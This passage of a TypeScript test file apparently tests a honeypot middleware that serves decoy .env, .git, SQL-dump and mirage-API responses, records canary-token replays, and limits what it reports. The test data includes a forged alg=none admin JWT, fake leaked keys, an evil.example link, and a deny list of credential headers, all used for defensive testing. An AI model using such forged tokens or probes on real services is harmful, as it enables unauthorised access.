  const secrets = /4242|cvc|jane|DE89|topsecret|user_8841|billing:write|prod-key-7|RS256|card_holder|c2lnbmF0dXJl/
  const sensitive = (ip: string, authorization: string) =>
    site.request('/api/v1/payments?card_holder=jane.doe%40example.com&iban=DE89370400440532013000', ip, {
      method: 'POST',
      body: JSON.stringify({ card: '4242424242424242', cvc: '123' }),
      headers: { authorization, cookie: 'session=topsecret', 'content-type': 'application/json' },
    })

  // A real user behind a quarantined address, with their own (non-canary) token.
  const first = sensitive('198.51.100.61', `Bearer ${jwt}`)
  await assertLocal401(await site.handle(first))
  assert.equal(first.bodyUsed, false)
  await site.settled()
  // The only thing sent is a counter.
  assert.deepEqual(plane.calls.map((c) => c.path), ['/v1/events'])
  assert.deepEqual(plane.eventBatches, [{ schema_version: 1, events: [], local_401_blocks_delta: 1 }])
  assert.doesNotMatch(plane.calls.map((c) => c.raw).join('\n'), secrets)

  // A canary presented to an ordinary route: the path is reported, and nothing else about the request.
  const second = sensitive('203.0.113.5', `Bearer ${await canaryFor(51)}`)
  await assertLocal401(await site.handle(second))
  assert.equal(second.bodyUsed, false)
  await site.settled()
  assert.equal(paths('/v1/decoy').length, 0)
  const replay = plane.events.find((e) => e.event_type === 'decoy_key_replay')!
  assert.equal(replay.target_path, '/api/v1/payments')
  assert.deepEqual(Object.keys(replay).sort(), [
    'event_type', 'hop_depth', 'ip_is_hashed', 'ip_or_hash', 'method', 'recon_ip_hash', 'target_path', 'trap_id', 'ts_ms', 'user_agent',
  ])
  assert.doesNotMatch(plane.calls.map((c) => c.raw).join('\n'), secrets)
  assert.deepEqual(site.reached, ['GET /'])
})

test('body preview, query and token summary are sent for verified trap endpoints only, and the preview can be turned off', async () => {
  const { keys, templates } = await tenant(KEY_A)
  const validJwt = await mintToken(keys, 'jwt_like', { trapId: 88, reconIpHash: 512 }, 'sk_live_')
  const site = app({ dotfiles: true })

  // 1. Canary JWT on a mirage endpoint POST: body cut at 2,048 bytes; custom headers, but no credential, address or personal one.
  const res1 = await site.send(`${templates.miragePath}?tenant_id=101&sort=desc`, '198.51.100.70', {
    method: 'POST',
    headers: {
      authorization: `Bearer ${validJwt}`,
      cookie: 'session=super_secret_cookie',
      'x-tenant-org': 'acme-ops',
      'x-legacy-auth': 'v1-legacy',
      'x-build-sig': 'sig_abc123',
      'x-forwarded-host': 'admin.internal',
      'x-plan-tier': 'trace',
      'content-type': 'application/json',
      'x-customer-email': 'john.doe@example.com',
    },
    body: 'A'.repeat(3500),
  })
  assert.equal(res1.status, 200)
  const decoy1 = plane.decoys.at(-1)!
  assert.equal(decoy1.probe_kind, 'mirage_endpoint')
  assert.equal(decoy1.query_raw, 'tenant_id=101&sort=desc')
  assert.equal(decoy1.decoy_body_preview?.length, 2048)
  assert.equal(decoy1.recon_ip_hash, 512)
  assert.deepEqual(Object.keys(decoy1.probe_headers ?? {}).sort(), [
    'authorization_meta', 'content-type', 'x-build-sig', 'x-legacy-auth', 'x-plan-tier', 'x-tenant-org',
  ])
  assert.match(decoy1.probe_headers!.authorization_meta!, /^jwt:alg=HS256;sub=svc-[a-z]+;scope=internal:read;iat=\d+;tampered=false$/)
  const rawSent = plane.calls.map((c) => c.raw).join('\n')
  assert.doesNotMatch(rawSent, /super_secret_cookie|john\.doe|admin\.internal/i)
  assert.ok(!rawSent.includes(validJwt.split('.')[2]!))

  // 2. A forged alg=none token on a mirage endpoint is summarised; that is the attack being recorded.
  const algNone = `${b64({ alg: 'none', kid: 'k-prod-01', typ: 'JWT' })}.${b64({ sub: 'admin', scope: 'billing:write', iat: 1700000000 })}.`
  await site.send(templates.miragePath, '198.51.100.71', bearer(algNone))
  assert.equal(
    plane.decoys.at(-1)!.probe_headers?.authorization_meta,
    'jwt:alg=none;kid=k-prod-01;sub=admin;scope=billing:write;iat=1700000000;tampered=true',
  )
  // 3. A non-JWT secret is never summarised or forwarded.
  await site.send(templates.miragePath, '198.51.100.72', bearer('sk_real_secret_do_not_forward_123456'))
  assert.equal(plane.decoys.at(-1)!.probe_headers?.authorization_meta, undefined)
  assert.ok(!plane.calls.at(-1)!.raw.includes('sk_real_secret_do_not_forward_123456'))

  // 4. Only endpoints that accept writes read a body: a signed API hop does, a dotfile probe does not,
  //    and a token summary is sent for mirage endpoints alone.
  const hop = site.request(await mintApiHop(keys, templates, 1, 5, await cohortOf(keys, '198.51.100.73')), '198.51.100.73', {
    method: 'PUT',
    body: '{"op":"replace"}',
    headers: { authorization: `Bearer ${algNone}` },
  })
  await site.handle(hop)
  assert.equal(plane.decoys.at(-1)!.decoy_body_preview, '{"op":"replace"}')
  assert.equal(plane.decoys.at(-1)!.probe_headers?.authorization_meta, undefined)
  for (const [path, method] of [['/.env', 'POST'], [templates.sourcemapPath, 'POST'], [templates.openapiPath, 'PUT'], [templates.miragePath, 'DELETE']] as const) {
    const req = site.request(path, '198.51.100.74', { method, body: '{"secret":"dont_read"}' })
    assert.equal((await site.handle(req)).status, 200)
    assert.equal(req.bodyUsed, false, `${method} ${path}`)
    assert.equal(plane.decoys.at(-1)!.decoy_body_preview, undefined)
  }
  await site.settled()

  // 5. sendDecoyBodyPreview: false: no request body is read anywhere, and nothing else changes.
  const quiet = app({ sendDecoyBodyPreview: false })
  for (const path of [templates.miragePath, await mintApiHop(keys, templates, 1, 5, null)]) {
    const req = quiet.request(`${path}?q=1`, '198.51.100.75', { method: 'POST', body: '{"note":"zebra-quartz-17"}' })
    assert.equal((await quiet.handle(req)).status, 200)
    assert.equal(req.bodyUsed, false)
    assert.equal(await req.text(), '{"note":"zebra-quartz-17"}')
    assert.equal(plane.decoys.at(-1)!.decoy_body_preview, undefined)
    assert.equal(plane.decoys.at(-1)!.query_raw, 'q=1')
  }
  await quiet.settled()
  assert.doesNotMatch(plane.calls.map((c) => c.raw).join('\n'), /zebra-quartz|dont_read/)
})

test('custom x- headers go to the decoy renderer on trap paths only: eight at most, 512 bytes in all, never a credential, address or platform header', async () => {
  const { keys, templates } = await tenant(KEY_A)
  const site = app({ dotfiles: true })
  const ip = '198.51.100.130'
  const sent = () => plane.decoys.at(-1)!.probe_headers ?? {}

  // 1. Lower-cased, in the order the runtime lists them (a Headers object: alphabetical), next to Content-Type.
  await site.send('/.env', ip, {
    headers: {
      'X-Zone': 'eu-1', 'x-plan-tier': 'gold', 'X-Legacy-Auth': 'v1', 'x-build-sig': 'ab12', 'content-type': 'text/plain',
      accept: 'text/html', referer: 'https://other.example/',
    },
  })
  assert.deepEqual(Object.entries(sent()), [
    ['content-type', 'text/plain'], ['x-build-sig', 'ab12'], ['x-legacy-auth', 'v1'], ['x-plan-tier', 'gold'], ['x-zone', 'eu-1'],
  ])

  // 2. Eight at most: the ninth and tenth are dropped.
  await site.send(templates.miragePath, ip, { headers: Object.fromEntries(Array.from({ length: 10 }, (_, i) => [`x-n${i}`, `v${i}`])) })
  assert.deepEqual(Object.keys(sent()), ['x-n0', 'x-n1', 'x-n2', 'x-n3', 'x-n4', 'x-n5', 'x-n6', 'x-n7'])

  // 3. 512 bytes of names and values in all. What does not fit is left out whole, and a smaller header after it still goes.
  await site.send('/.env', ip, {
    headers: { 'x-a': 'f'.repeat(125), 'x-b': 'f'.repeat(125), 'x-c': 'f'.repeat(125), 'x-d': 'f'.repeat(120), 'x-e': 'toolong', 'x-f': 'ok', 'x-g': 'z' },
  })
  assert.deepEqual(
    Object.entries(sent()).map(([name, value]) => [name, value.length]),
    [['x-a', 125], ['x-b', 125], ['x-c', 125], ['x-d', 120], ['x-f', 2]],
  )

  // 4. One header: a name over 64 bytes or a value over 128 is left out, not cut. Bytes are counted, not characters.
  const [name64, name65] = [`x-${'n'.repeat(62)}`, `x-${'n'.repeat(63)}`]
  await site.send('/.env', ip, {
    headers: {
      [name64]: 'kept', [name65]: 'dropped', 'x-v128': 'v'.repeat(128), 'x-v129': 'v'.repeat(129),
      'x-u128': 'é'.repeat(64), 'x-u130': 'é'.repeat(65), 'x-empty': '',
    },
  })
  assert.deepEqual(Object.entries(sent()), [[name64, 'kept'], ['x-u128', 'é'.repeat(64)], ['x-v128', 'v'.repeat(128)]])

  // 5. Never forwarded, whatever the value: credentials and this package's own markers, the client's address and the
  //    proxy chain, what platforms and tracers add, and any name that says secret or person. "auth" and "sig" alone are fine.
  const never = [
    'cookie', 'set-cookie', 'authorization', 'proxy-authorization', 'x-api-key', 'api-key',
    'forwarded', 'x-real-ip', 'cf-connecting-ip', 'fly-client-ip', 'true-client-ip', 'x-vercel-forwarded-for', 'via',
    'x-client-ip', 'x-cluster-client-ip', 'x-originating-ip', 'x-remote-ip', 'x-remote-addr',
    'x-cloud-trace-context', 'x-matched-path', 'x-request-id', 'x-correlation-id', 'x-trace-id',
    'x-counterrealm-bypass', 'x-counterrealm-drill', 'x-cr-internal', 'x-forwarded-host', 'x-forwarded-proto', 'x-original-url',
    'x-vercel-id', 'x-amz-cf-id', 'x-amzn-trace-id', 'x-goog-request-params', 'x-google-backend', 'x-appengine-country',
    'x-ms-client-principal', 'x-azure-ref', 'x-arr-ssl', 'x-envoy-peer-metadata', 'x-nf-geo', 'x-akamai-edgescape',
    'x-fastly-client', 'x-sucuri-country', 'x-middleware-subrequest', 'x-nextjs-data', 'x-invoke-path', 'x-now-deployment',
    'x-b3-traceid', 'x-datadog-parent-id',
    'x-upload-token', 'x-shared-secret', 'x-session-id', 'x-cookie-consent', 'x-db-password', 'x-client-credential',
    'x-csrf', 'x-xsrf', 'x-partner-apikey', 'x-partner-api-key', 'x-id-jwt', 'x-user-id', 'x-customer-email',
  ]
  const headers = new Headers(never.map((name): [string, string] => [name, 'never-forward-this']))
  for (const name of ['x-build-sig', 'x-keep', 'x-legacy-auth']) headers.set(name, 'kept')
  await site.send('/.env', ip, { headers })
  assert.deepEqual(Object.entries(sent()), [['x-build-sig', 'kept'], ['x-keep', 'kept'], ['x-legacy-auth', 'kept']])
  await site.settled()
  assert.ok(plane.calls.every((c) => !c.raw.includes('never-forward-this')))

  // 6. An ordinary route: the control plane is not asked and nothing about the request is sent.
  const calls = plane.calls.length
  const ordinary = await site.send('/api/orders', ip, {
    method: 'POST',
    body: '{}',
    headers: { 'x-plan-tier': 'gold-9f2c', 'x-build-sig': 'sig-77aa', 'content-type': 'application/json' },
  })
  assert.equal(await ordinary.text(), 'app')
  await site.settled()
  assert.equal(plane.calls.length, calls)

  // 7. Header names are listed on trap paths and nowhere else, whoever asks; an oddly behaved reader is cleaned up after.
  const engine = new Engine({ apiKey: KEY_A, endpoint: plane.url, trustedProxies: 1, dotfiles: true })
  const work = background()
  let listings = 0
  const evaluate = (pathname: string, extra: Record<string, string> = {}, method = 'GET') => {
    const held = new Headers({ 'x-forwarded-for': ip, ...extra })
    return engine.evaluate({
      method,
      pathname,
      search: '',
      hostname: 'app.example.com',
      host: 'app.example.com',
      stackHint: 'fetch',
      waitUntil: work.waitUntil,
      headers: {
        get: (name) => (name === 'x-odd' ? ' a\r\nb\0c ' : held.get(name)),
        keys: () => (listings++, ['X-Odd', 'x-odd', ...held.keys()]),
      },
    })
  }
  assert.equal(await evaluate('/'), null)
  assert.equal(await evaluate('/api/orders', { 'x-plan-tier': 'gold' }, 'POST'), null)
  assert.equal((await evaluate('/api/orders', { 'x-api-key': await mintToken(keys, 'stripe_like', { trapId: 62 }, 'sk_live_') }))?.status, 401)
  assert.equal(listings, 0)
  assert.equal((await evaluate('/.env', { 'x-plan-tier': 'gold' }))?.status, 200)
  assert.equal(listings, 1)
  assert.deepEqual(Object.entries(sent()), [['x-odd', 'abc'], ['x-plan-tier', 'gold']])
  await work.settled()
})

test('keyed trap paths: the decoy request says which part of the decoy API was addressed, and trap events say their kind', async () => {
  const { keys, templates } = await tenant(KEY_A)
  const site = app({ dotfiles: true })
  const ip = '198.51.100.90'

  // The path no longer contains a literal the control plane could match, so the middleware states it.
  const scopes: [string, string | undefined][] = [
    [templates.miragePath, 'endpoint'],
    [`${templates.miragePath}/`, 'endpoint'],
    [`${templates.miragePath}/tx_901/export`, 'subresource'],
    [templates.openapiPrefix, 'ops'],
    [`${templates.openapiPrefix}/system/audit`, 'ops'],
    [templates.openapiPath, undefined],
    [templates.sourcemapPath, undefined],
    ['/.env', undefined],
  ]
  for (const [path, scope] of scopes) {
    assert.equal((await site.send(path, ip)).status, 200, path)
    assert.equal(plane.decoys.at(-1)!.path, path)
    assert.equal(plane.decoys.at(-1)!.mirage_scope, scope, path)
  }
  assert.equal((await site.send(await mintApiHop(keys, templates, 1, 5, await cohortOf(keys, ip)), ip)).status, 200)
  assert.equal((await site.send('/pricing', ip)).status, 200)
  await site.settled()

  const kinds = plane.events.filter((e) => e.event_type === 'decoy_served').map((e) => e.probe_kind).sort()
  assert.deepEqual(kinds, [
    'dotfile_env', 'mirage_endpoint', 'mirage_endpoint', 'mirage_endpoint', 'mirage_endpoint', 'mirage_endpoint',
    'openapi_gravity', 'polymorphic_hop', 'sourcemap_mirage',
  ])

  // An event that is not about a trap path carries no kind: a canary replay on an ordinary route.
  await site.send('/api/orders', '198.51.100.91', bearer(await canaryFor(31)))
  await site.settled()
  const replay = plane.events.find((e) => e.event_type === 'decoy_key_replay')!
  assert.equal(replay.target_path, '/api/orders')
  assert.ok(!('probe_kind' in replay) && !('mirage_scope' in replay))
})

test('a binary decoy arrives byte for byte through the fetch and Next.js adapters, and a body_b64 that does not decode is a malformed reply', async () => {
  const { templates } = await tenant(KEY_A)
  const sql = '-- PostgreSQL database dump\n\nCOPY public.api_keys (id, token) FROM stdin;\n1\tsk_live_abcdefghijklmnop\n\\.\n'
  const gz = gzipSync(sql)
  // What a git index looks like to a JSON string: a magic word, then every byte value there is.
  const index = Buffer.concat([Buffer.from('DIRC'), Buffer.from(Uint8Array.from({ length: 256 }, (_, i) => i)), Buffer.from([0xff, 0xfe, 0x80, 0x00])])
  let binary: unknown
  plane.behaviour.onDecoy = (request): MockDecoyReply | null => {
    if (request.path.endsWith('.sql.gz')) return { status: 200, headers: { 'content-type': 'application/gzip' }, body: sql, body_b64: gz.toString('base64') }
    if (request.path.endsWith('/index')) return { status: 200, headers: {}, body: '', body_b64: index.toString('base64') }
    if (request.path === '/dump.sql') return { status: 200, headers: { 'content-type': 'application/sql' }, body: sql, body_b64: binary }
    if (request.path === '/old.bak') return { status: 999, body: sql }
    if (request.path === templates.miragePath) return { status: 200, body: '{}', body_b64: binary }
    return null
  }
  const site = app({ dotfiles: true })
  const ip = '198.51.100.110'
  const bytesOf = async (res: Response) => Buffer.from(await res.arrayBuffer())

  // 1. The gzip stream is served as it is: magic number first, not UTF-8, and it unpacks to the dump.
  const res = await site.send('/backup.sql.gz', ip)
  const received = await bytesOf(res)
  assert.equal(res.status, 200)
  assert.equal(res.headers.get('content-type'), 'application/gzip')
  assert.equal(res.headers.get('content-encoding'), null)
  assert.deepEqual([received[0], received[1]], [0x1f, 0x8b])
  assert.throws(() => new TextDecoder('utf-8', { fatal: true }).decode(received))
  assert.ok(received.equals(gz), 'the bytes changed on the way')
  assert.equal(gunzipSync(received).toString(), sql)
  // Not HTML or JSON, so no hook pointers.
  assert.equal(res.headers.get('x-sourcemap'), null)
  assert.equal(res.headers.get('link'), null)

  // 2. HEAD: the same headers and no body, as for a text decoy.
  for (const path of ['/backup.sql.gz', '/dump.sql']) {
    const [get, head] = [await site.send(path, ip), await site.send(path, ip, { method: 'HEAD' })]
    assert.equal(head.status, 200, path)
    assert.deepEqual(Object.fromEntries(head.headers), Object.fromEntries(get.headers), path)
    assert.equal((await bytesOf(head)).byteLength, 0, path)
  }

  // 3. Every byte value survives; bytes without a declared type are not called text, and carry no hook pointers.
  const idx = await site.send('/.git/index', ip)
  assert.ok((await bytesOf(idx)).equals(index))
  assert.equal(idx.headers.get('content-type'), 'application/octet-stream')
  assert.equal(idx.headers.get('x-sourcemap'), null)
  assert.equal(idx.headers.get('link'), null)

  // 4. The Next.js adapter serves the same bytes.
  const next = withCounterRealm(() => new Response('app'), { apiKey: KEY_A, endpoint: plane.url, trustedProxies: 1, dotfiles: true })
  const work = background()
  const viaNext = (await next(new Request(`${ORIGIN}/backup.sql.gz`, { headers: { 'x-forwarded-for': ip } }), { waitUntil: work.waitUntil })) as Response
  assert.ok((await bytesOf(viaNext)).equals(gz))
  await work.settled()

  // 5. No binary body: the text is served, as before.
  for (const absent of ['', null]) {
    binary = absent
    assert.equal(await (await site.send('/dump.sql', ip)).text(), sql)
  }

  // 6. A value that is not standard, padded base64 makes the whole reply malformed. It is handled as a
  //    reply with an unusable status is: the probe goes to the app, and a signed path answers 404.
  const reference = await site.send('/old.bak', ip)
  assert.deepEqual([reference.status, await reference.text()], [200, 'app'])
  const padded = gz.toString('base64')
  const malformed: unknown[] = [
    '!!!!', 'H4sIA', 'H4=I', ` ${padded}`, `${padded}\n`, padded.replace(/=+$/, '') + (padded.endsWith('=') ? '' : 'A'),
    gz.toString('base64url').replace(/[^-_]/g, '').padEnd(4, '-'), 12345, true, { data: padded }, [padded],
  ]
  for (const value of malformed) {
    binary = value
    site.reached.length = 0
    const probe = await site.send('/dump.sql', ip)
    assert.deepEqual([probe.status, await probe.text()], [200, 'app'], JSON.stringify(value))
    assert.deepEqual(site.reached, ['GET /dump.sql'])
    const signed = await site.send(templates.miragePath, ip)
    assert.deepEqual([signed.status, await signed.text()], [404, 'Not Found'], JSON.stringify(value))
    assert.deepEqual(site.reached, ['GET /dump.sql'])
  }
  await site.settled()
  // Neither the text nor the bytes of a malformed reply were served, and it was reported as no decoy.
  const dumpEvents = plane.events.filter((e) => e.target_path === '/dump.sql').map((e) => e.event_type)
  assert.equal(dumpEvents.filter((type) => type === 'probe_observed').length, malformed.length)
  assert.equal(plane.events.filter((e) => e.target_path === '/old.bak')[0]!.event_type, 'probe_observed')
})

// ------------------------------------------------------------------- hooks

test('hook headers go only on 200 HTML/JSON answers the adapter can see, and never replace the app\'s Link', async () => {
  const { templates } = await tenant(KEY_A)
  const hookLink = `<${templates.openapiPath}>; rel="describedby"`
  const appLink = '</style.css>; rel="preload"; as="style", <https://cdn.example/>; rel="preconnect"'
  const respond = (req: Request) => {
    const path = new URL(req.url).pathname
    const html = (status: number, extra: Record<string, string> = {}) =>
      new Response(status === 204 || status === 304 ? null : '<html>hi</html>', { status, headers: { 'content-type': 'text/html; charset=utf-8', ...extra } })
    if (path === '/page') return html(200, { link: appLink })
    if (path === '/api/data') return new Response('{"items":[]}', { headers: { 'content-type': 'application/json' } })
    if (path === '/has-map') return html(200, { 'x-sourcemap': '/real.js.map' })
    if (path === '/redirect') return html(302, { location: '/login', link: appLink })
    if (path === '/img.png') return new Response('PNG', { headers: { 'content-type': 'image/png' } })
    if (path === '/api/webhooks/stripe') return new Response('{"ok":true}', { headers: { 'content-type': 'application/json' } })
    const status = /^\/status\/(\d+)$/.exec(path)
    if (status) return html(Number(status[1]), { link: appLink })
    return new Response('plain', { headers: { 'content-type': 'text/plain' } })
  }
  const site = app({}, respond)

  // An adapter that sees the response: both pointers, and the app's Link is extended, not replaced.
  const page = await site.send('/page', '203.0.113.10')
  assert.equal(page.headers.get('x-sourcemap'), templates.sourcemapPath)
  assert.equal(page.headers.get('link'), `${appLink}, ${hookLink}`)
  assert.equal(await page.text(), '<html>hi</html>')
  for (const method of ['GET', 'HEAD']) {
    const json = await site.send('/api/data', '203.0.113.10', { method })
    assert.equal(json.headers.get('x-sourcemap'), templates.sourcemapPath)
    assert.equal(json.headers.get('link'), hookLink)
  }
  const hasMap = await site.send('/has-map', '203.0.113.10')
  assert.equal(hasMap.headers.get('x-sourcemap'), '/real.js.map')
  assert.equal(hasMap.headers.get('link'), hookLink)

  // Not on anything that is not a 200: a 404 or an error must not advertise, and their own Link stays as it was.
  for (const status of [201, 204, 301, 304, 401, 403, 404, 410, 500, 503]) {
    const res = await site.send(`/status/${status}`, '203.0.113.10')
    assert.equal(res.status, status)
    assert.equal(res.headers.get('x-sourcemap'), null, String(status))
    assert.equal(res.headers.get('link'), appLink, String(status))
  }
  for (const [path, init] of [
    ['/redirect', {}],
    ['/img.png', {}],
    ['/plain', {}],
    ['/api/webhooks/stripe', { method: 'GET' }],
    ['/api/webhooks/stripe', { method: 'POST', body: '{"id":"evt_1"}' }],
    ['/api/data', { method: 'POST', body: '{"x":1}' }],
  ] as const) {
    const res = await site.send(path, '203.0.113.10', init)
    assert.equal(res.headers.get('x-sourcemap'), null, path)
    assert.ok(!res.headers.get('link')?.includes(templates.openapiPath), path)
  }
  await site.settled()
  assert.equal(paths('/v1/decoy').length, 0)

  // Next.js middleware returns "continue" and never sees the route's answer. Whatever it put on that
  // response Next.js would lay over the route's own headers, on a 404 as much as on a 200: so, nothing.
  const next = () => new Response(null, { headers: { 'x-middleware-next': '1' } })
  const work = background()
  const event = { waitUntil: work.waitUntil }
  type Run = (req: Request, event: object) => Promise<Response>
  const wrapped = withCounterRealm(async () => next(), { apiKey: KEY_A, endpoint: plane.url, trustedProxies: 1 })
  const standalone = createFetchMiddleware({ apiKey: KEY_A, endpoint: plane.url, trustedProxies: 1 })
  for (const run of [wrapped, standalone] as Run[]) {
    for (const path of ['/', '/page', '/pricing', '/missing-page', '/api/data']) {
      const res = await run(new Request(ORIGIN + path, { headers: { 'x-forwarded-for': '203.0.113.11' } }), event)
      assert.deepEqual([...res.headers], [['x-middleware-next', '1']], path)
    }
  }

  // nextHookPaths: the operator names routes known to answer 200. X-SourceMap only, on GET and HEAD, exact paths.
  const listed = { apiKey: KEY_A, endpoint: plane.url, trustedProxies: 1, nextHookPaths: ['/', '/pricing'] }
  for (const run of [withCounterRealm(async () => next(), listed), createFetchMiddleware(listed)] as Run[]) {
    for (const [path, method] of [['/', 'GET'], ['/pricing', 'GET'], ['/pricing', 'HEAD'], ['/pricing?plan=pro', 'GET']] as const) {
      const res = await run(new Request(ORIGIN + path, { method, headers: { 'x-forwarded-for': '203.0.113.11' } }), event)
      assert.deepEqual([...res.headers].sort(), [['x-middleware-next', '1'], ['x-sourcemap', templates.sourcemapPath]], `${method} ${path}`)
    }
    for (const [path, method] of [['/pricing/', 'GET'], ['/pricing/enterprise', 'GET'], ['/Pricing', 'GET'], ['/other', 'GET'], ['/pricing', 'POST'], ['/', 'DELETE']] as const) {
      const res = await run(new Request(ORIGIN + path, { method, headers: { 'x-forwarded-for': '203.0.113.11' } }), event)
      assert.deepEqual([...res.headers], [['x-middleware-next', '1']], `${method} ${path}`)
    }
  }
  // A real response from the handler (an auth redirect, a JSON refusal) is judged like any other response.
  const guarded = withCounterRealm(
    async (req: Request) =>
      new URL(req.url).pathname === '/pricing'
        ? new Response('{"error":"sign in"}', { status: 401, headers: { 'content-type': 'application/json', link: appLink } })
        : new Response('{"ok":true}', { headers: { 'content-type': 'application/json', link: appLink } }),
    listed,
  )
  const from = { headers: { 'x-forwarded-for': '203.0.113.11' } }
  const refused = await guarded(new Request(`${ORIGIN}/pricing`, from), event)
  assert.equal(refused.headers.get('x-sourcemap'), null)
  assert.equal(refused.headers.get('link'), appLink)
  const answered = await guarded(new Request(`${ORIGIN}/api/me`, from), event)
  assert.equal(answered.headers.get('x-sourcemap'), templates.sourcemapPath)
  assert.equal(answered.headers.get('link'), `${appLink}, ${hookLink}`)
  await work.settled()

  // Infrastructure healthcheck User-Agents omit X-SourceMap and Link across Fetch and Next.js nextHookPaths.
  for (const ua of ['kube-probe/1.31', 'ELB-HealthChecker/2.0', 'Fly-Healthcheck', 'GoogleHC/1.0', 'Vercel/1.0', 'Checkly/1.0', 'DatadogSynthetics', 'Mozilla/5.0+(compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)']) {
    const res = await site.send('/page', '203.0.113.10', { headers: { 'user-agent': ua } })
    assert.equal(res.headers.get('x-sourcemap'), null, ua)
    assert.equal(res.headers.get('link'), appLink, ua)
    for (const run of [withCounterRealm(async () => next(), listed), createFetchMiddleware(listed)] as Run[]) {
      const cont = await run(new Request(`${ORIGIN}/pricing`, { headers: { 'x-forwarded-for': '203.0.113.11', 'user-agent': ua } }), event)
      assert.deepEqual([...cont.headers], [['x-middleware-next', '1']], ua)
    }
  }

  // Off outside active mode, and on request.
  for (const options of [{ mode: 'observe_only' as const }, { mode: 'passthrough' as const }, { preemptiveHooks: false }]) {
    const off = app({ ...options, nextHookPaths: ['/page'] }, respond)
    const res = await off.send('/page', '203.0.113.10')
    assert.equal(res.headers.get('x-sourcemap'), null)
    assert.equal(res.headers.get('link'), appLink)
    await off.settled()
  }
})

test('a 200 HTML/JSON decoy points at the tenant\'s other hooks, minted locally, and never at itself', async () => {
  const { keys, templates } = await tenant(KEY_A)
  const hookLink = `<${templates.openapiPath}>; rel="describedby"`
  let reply = { status: 200, type: 'application/json; charset=utf-8' }
  plane.behaviour.onDecoy = () => ({
    status: reply.status,
    // The control plane cannot set either pointer itself.
    headers: { 'content-type': reply.type, link: '<https://evil.example/spec>; rel="describedby"', 'x-sourcemap': '/evil.map' },
    body: '{"ok":true}',
  })
  const site = app({ dotfiles: true })
  const pointers = async (path: string, init: RequestInit = {}) => {
    const res = await site.send(path, '203.0.113.90', init)
    return [res.status, res.headers.get('x-sourcemap'), res.headers.get('link')]
  }
  const hop = await mintApiHop(keys, templates, 1, 7, null)

  assert.deepEqual(await pointers('/.env'), [200, templates.sourcemapPath, hookLink])
  assert.deepEqual(await pointers(hop), [200, templates.sourcemapPath, hookLink])
  assert.deepEqual(await pointers(hop, { method: 'HEAD' }), [200, templates.sourcemapPath, hookLink])
  assert.deepEqual(await pointers(templates.miragePath), [200, templates.sourcemapPath, hookLink])
  // The source map does not name itself as its own source map, nor the spec itself as its description.
  assert.deepEqual(await pointers(templates.sourcemapPath), [200, null, hookLink])
  assert.deepEqual(await pointers(templates.openapiPath), [200, templates.sourcemapPath, null])
  // Same rules as for real responses: GET/HEAD, status 200, HTML or JSON.
  assert.deepEqual(await pointers(templates.miragePath, { method: 'POST', body: '{}' }), [200, null, null])
  reply = { status: 200, type: 'text/html' }
  assert.deepEqual(await pointers('/.env'), [200, templates.sourcemapPath, hookLink])
  reply = { status: 200, type: 'text/plain; charset=utf-8' }
  assert.deepEqual(await pointers('/.env'), [200, null, null])
  for (const status of [201, 202, 400, 401, 403, 404]) {
    reply = { status, type: 'application/json' }
    assert.deepEqual(await pointers(hop), [status, null, null])
  }
  await site.settled()

  reply = { status: 200, type: 'application/json' }
  for (const options of [{ preemptiveHooks: false, dotfiles: true }, { mode: 'observe_only' as const, dotfiles: true }]) {
    const off = app(options)
    const res = await off.send('/.env', '203.0.113.91')
    assert.deepEqual([res.status, res.headers.get('x-sourcemap'), res.headers.get('link')], [200, null, null])
    await off.settled()
  }
})

test('a decoy carries no header that every install sends', async () => {
  const [a, b] = [app({ dotfiles: true }), app({ apiKey: KEY_B, dotfiles: true })]
  const [resA, resB] = [await a.send('/.env', '203.0.113.92'), await b.send('/.git/config', '203.0.113.92')]
  const [tenantA, tenantB] = [await tenant(KEY_A), await tenant(KEY_B)]
  for (const [res, { templates }] of [[resA, tenantA], [resB, tenantB]] as const) {
    assert.equal(res.status, 200)
    // The fixed pair `X-Robots-Tag: noindex, nofollow` + `Cache-Control: no-store` is gone.
    assert.equal(res.headers.get('x-robots-tag'), null)
    assert.equal(res.headers.get('cache-control'), templates.cacheControl)
    assert.match(templates.cacheControl, /no-store/)
    assert.deepEqual([...res.headers.keys()].sort(), ['cache-control', 'content-type'])
  }
  await Promise.all([a.settled(), b.settled()])
})

// ------------------------------------------------------- operational limits

test('a probe flood cannot hold more than two /v1/events posts open, and the queue is bounded', async (t) => {
  const warn = t.mock.method(console, 'warn', () => {})
  plane.behaviour.eventsDelayMs = 40
  const flood = directEngine(plane, { trustedProxies: 0, dotfiles: true })
  await Promise.all(
    Array.from({ length: 160 }, (_, i) => flood.run(`/.env.backup${i}`, { peer: `203.0.113.${(i % 200) + 1}` })),
  )
  await flood.settled()
  await flood.run('/', { peer: '203.0.113.1' })
  await flood.settled()
  assert.ok(plane.load.maxEventPostsInFlight <= 2, `${plane.load.maxEventPostsInFlight} posts were open at once`)
  assert.ok(plane.eventBatches.length <= 12, `${plane.eventBatches.length} posts for 160 probes`)
  assert.ok(plane.eventBatches.every((b) => b.events.length <= 100))
  // Batched, not lost.
  assert.equal(plane.events.length, 160)
  assert.equal(flood.engine.state.droppedEvents, 0)

  // Control plane refusing everything: the queue stops at its bound, the oldest events go first,
  // and after one failure the next attempt waits instead of being retried per request.
  plane.reset()
  plane.behaviour.mode = '401'
  const down = directEngine(plane, { trustedProxies: 0, dotfiles: true })
  const total = MAX_QUEUED_EVENTS + 150
  for (let start = 0; start < total; start += 50) {
    const batch = Math.min(50, total - start)
    await Promise.all(Array.from({ length: batch }, (_, i) => down.run(`/.env.n${start + i}`, { peer: '203.0.113.7' })))
  }
  await down.settled()
  const { state } = down.engine
  assert.equal(state.pendingEvents.length, MAX_QUEUED_EVENTS)
  assert.equal(state.droppedEvents, 150)
  const kept = new Set(state.pendingEvents.map((e) => e.target_path))
  assert.ok(kept.has(`/.env.n${total - 1}`) && kept.has('/.env.n150'))
  assert.ok(!kept.has('/.env.n0') && !kept.has('/.env.n149'))
  assert.ok(paths('/v1/events').length <= 2, `${paths('/v1/events').length} posts while the control plane was refusing`)
  assert.ok(warnings(warn).some((line) => /telemetry event\(s\) were dropped/.test(line)))
})

test('the operator is told when the control plane rejects the key or cannot be reached, at most once a minute, never with the key', async (t) => {
  const warn = t.mock.method(console, 'warn', () => {})
  const { keys } = await tenant(KEY_A)

  plane.behaviour.mode = '401'
  const rejected = app({ dotfiles: true })
  for (let i = 0; i < 12; i++) assert.equal(await (await rejected.send(`/.env.${i}`, '203.0.113.95')).text(), 'app')
  await rejected.settled()
  const auth = warnings(warn).filter((line) => /rejected the API key/.test(line))
